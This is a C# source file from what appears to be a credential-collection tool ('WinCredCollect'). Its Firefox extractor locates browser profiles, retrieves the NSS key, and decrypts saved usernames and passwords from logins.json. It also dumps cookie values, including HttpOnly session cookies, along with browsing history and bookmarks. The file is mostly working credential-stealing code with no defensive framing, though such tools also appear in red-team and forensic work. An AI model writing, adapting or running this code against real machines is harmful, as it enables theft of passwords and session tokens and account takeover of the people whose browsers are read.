using System;
using System.Collections.Generic;
using System.IO;
using System.Linq;
using System.Security.Cryptography;
using System.Text;
using WinCredCollect.Core;
using WinCredCollect.Crypto;
using WinCredCollect.IO;

namespace WinCredCollect.Browser.Firefox
{
    public sealed class FirefoxBrowserExtractor : IExtractor
    {
        private readonly BrowserConfig _cfg;
        private readonly HashSet<string> _categories;

        public FirefoxBrowserExtractor(BrowserConfig cfg, IEnumerable<string> categories = null)
        {
            _cfg = cfg;
            _categories = categories != null
                ? new HashSet<string>(categories, StringComparer.OrdinalIgnoreCase)
                : new HashSet<string>(new[] { "password", "cookie", "bookmark", "history" }, StringComparer.OrdinalIgnoreCase);
        }

        public string Name => "browser:" + _cfg.Key;

        public bool CanRun()
        {
            return Directory.Exists(_cfg.UserDataDir) &&
                   Directory.GetDirectories(_cfg.UserDataDir).Any(d =>
                       File.Exists(Path.Combine(d, "key4.db")) || File.Exists(Path.Combine(d, "logins.json")));
        }

        public ExtractResult Extract()
        {
            var items = new List<object>();
            var counts = new Dictionary<string, int>(StringComparer.OrdinalIgnoreCase);
            string session = Path.Combine(Path.GetTempPath(), "wcc_ff_" + Guid.NewGuid().ToString("N"));
            Directory.CreateDirectory(session);
            try
            {
                foreach (var profile in Directory.GetDirectories(_cfg.UserDataDir))
                {
                    var profileName = Path.GetFileName(profile);
                    byte[] globalKey = null;
                    try { globalKey = FirefoxNss.GetKey(profile, session); }
                    catch (Exception ex) { Log.Debug("firefox key {0}: {1}", profileName, ex.Message); }

                    if (_categories.Contains("password") && globalKey != null)
                    {
                        var logins = ExtractPasswords(profile, profileName, globalKey);
                        counts["password"] = counts.ContainsKey("password") ? counts["password"] + logins.Count : logins.Count;
                        items.AddRange(logins.Cast<object>());
                    }
                    if (_categories.Contains("cookie"))
                    {
                        var cookies = ExtractCookies(profile, profileName, session);
                        counts["cookie"] = counts.ContainsKey("cookie") ? counts["cookie"] + cookies.Count : cookies.Count;
                        items.AddRange(cookies.Cast<object>());
                    }
                    if (_categories.Contains("history"))
                    {
                        var hist = ExtractHistory(profile, profileName, session);
                        counts["history"] = counts.ContainsKey("history") ? counts["history"] + hist.Count : hist.Count;
                        items.AddRange(hist.Cast<object>());
                    }
                    if (_categories.Contains("bookmark"))
                    {
                        var bm = ExtractBookmarks(profile, profileName, session);
                        counts["bookmark"] = counts.ContainsKey("bookmark") ? counts["bookmark"] + bm.Count : bm.Count;
                        items.AddRange(bm.Cast<object>());
                    }
                }
                return ExtractResult.Ok(Name, items, counts);
            }
            catch (Exception ex)
            {
                return ExtractResult.Fail(Name, ex.Message);
            }
            finally
            {
                try { Directory.Delete(session, true); }
                catch (Exception ex) { Log.Debug("failed to clean temp dir {0}: {1}", session, ex.Message); }
            }
        }

        private List<LoginEntry> ExtractPasswords(string profile, string profileName, byte[] key)
        {
            var list = new List<LoginEntry>();
            var path = Path.Combine(profile, "logins.json");
            if (!File.Exists(path)) return list;
            try
            {
                var json = File.ReadAllText(path);
                var root = SimpleJson.ParseObject(json);
                var arr = SimpleJson.GetArray(root, "logins");
                if (arr == null) return list;
                foreach (var itemObj in arr)
                {
                    var item = itemObj as Dictionary<string, object>;
                    if (item == null) continue;
                    string encUser = SimpleJson.GetString(item, "encryptedUsername");
                    string encPass = SimpleJson.GetString(item, "encryptedPassword");
                    string hostname = SimpleJson.GetString(item, "hostname")
                                     ?? SimpleJson.GetString(item, "formSubmitURL")
                                     ?? "";
                    list.Add(new LoginEntry
                    {
                        Browser = "Firefox",
                        Profile = profileName,
                        Url = hostname,
                        Username = FirefoxNss.DecryptLoginField(key, encUser) ?? "",
                        Password = FirefoxNss.DecryptLoginField(key, encPass) ?? ""
                    });
                }
            }
            catch (Exception ex) { Log.Debug("firefox logins: {0}", ex.Message); }
            return list;
        }

        private List<CookieEntry> ExtractCookies(string profile, string profileName, string session)
        {
            var src = Path.Combine(profile, "cookies.sqlite");
            var copy = FileCopy.CopyToTemp(src, session);
            if (copy == null) return new List<CookieEntry>();
            return SqliteHelper.Query(copy,
                "SELECT host, name, path, value, expiry, isSecure, isHttpOnly FROM moz_cookies",
                r => new CookieEntry
                {
                    Browser = "Firefox",
                    Profile = profileName,
                    Host = r.IsDBNull(0) ? "" : r.GetString(0),
                    Name = r.IsDBNull(1) ? "" : r.GetString(1),
                    Path = r.IsDBNull(2) ? "" : r.GetString(2),
                    Value = r.IsDBNull(3) ? "" : r.GetString(3),
                    ExpireAt = r.IsDBNull(4) ? (DateTime?)null : FromUnix(Convert.ToInt64(r.GetValue(4))),
                    IsSecure = !r.IsDBNull(5) && Convert.ToInt32(r.GetValue(5)) != 0,
                    IsHttpOnly = !r.IsDBNull(6) && Convert.ToInt32(r.GetValue(6)) != 0
                });
        }

        private List<HistoryEntry> ExtractHistory(string profile, string profileName, string session)
        {
            var src = Path.Combine(profile, "places.sqlite");
            var copy = FileCopy.CopyToTemp(src, session);
            if (copy == null) return new List<HistoryEntry>();
            return SqliteHelper.Query(copy,
                "SELECT url, title, visit_count, last_visit_date FROM moz_places WHERE url IS NOT NULL ORDER BY last_visit_date DESC LIMIT 5000",
                r => new HistoryEntry
                {
                    Browser = "Firefox",
                    Profile = profileName,
                    Url = r.IsDBNull(0) ? "" : r.GetString(0),
                    Title = r.IsDBNull(1) ? "" : r.GetString(1),
                    VisitCount = r.IsDBNull(2) ? 0 : Convert.ToInt64(r.GetValue(2)),
                    LastVisit = r.IsDBNull(3) ? (DateTime?)null : FromFirefoxTime(Convert.ToInt64(r.GetValue(3)))
                });
        }

        private List<BookmarkEntry> ExtractBookmarks(string profile, string profileName, string session)
        {
            var list = new List<BookmarkEntry>();
            var src = Path.Combine(profile, "places.sqlite");
            var copy = FileCopy.CopyToTemp(src, session);
            if (copy == null) return list;

            // Pure SQLite parser has no JOIN — load places then bookmarks
            var urls = new Dictionary<long, string>();
            foreach (var row in SqliteHelper.Query(copy, "SELECT id, url FROM moz_places",
                r => new { Id = r.IsDBNull(0) ? 0L : Convert.ToInt64(r.GetValue(0)), Url = r.IsDBNull(1) ? null : r.GetString(1) }))
            {
                if (!string.IsNullOrEmpty(row.Url))
                    urls[row.Id] = row.Url;
            }

            foreach (var bm in SqliteHelper.Query(copy, "SELECT title, fk, type FROM moz_bookmarks",
                r => new
                {
                    Title = r.IsDBNull(0) ? "" : r.GetString(0),
                    Fk = r.IsDBNull(1) ? 0L : Convert.ToInt64(r.GetValue(1)),
                    Type = r.IsDBNull(2) ? 0 : Convert.ToInt32(r.GetValue(2))
                }))
            {
                if (bm.Type != 1) continue;
                string url;
                if (!urls.TryGetValue(bm.Fk, out url) || string.IsNullOrEmpty(url)) continue;
                list.Add(new BookmarkEntry
                {
                    Browser = "Firefox",
                    Profile = profileName,
                    Name = bm.Title ?? "",
                    Url = url,
                    Folder = ""
                });
            }
            return list;
        }

        private static DateTime? FromUnix(long sec)
        {
            if (sec <= 0) return null;
            try { return new DateTime(1970, 1, 1, 0, 0, 0, DateTimeKind.Utc).AddSeconds(sec); }
            catch { return null; }
        }

        private static DateTime? FromFirefoxTime(long us)
        {
            if (us <= 0) return null;
            try { return new DateTime(1970, 1, 1, 0, 0, 0, DateTimeKind.Utc).AddTicks(us * 10); }
            catch { return null; }
        }
    }
}
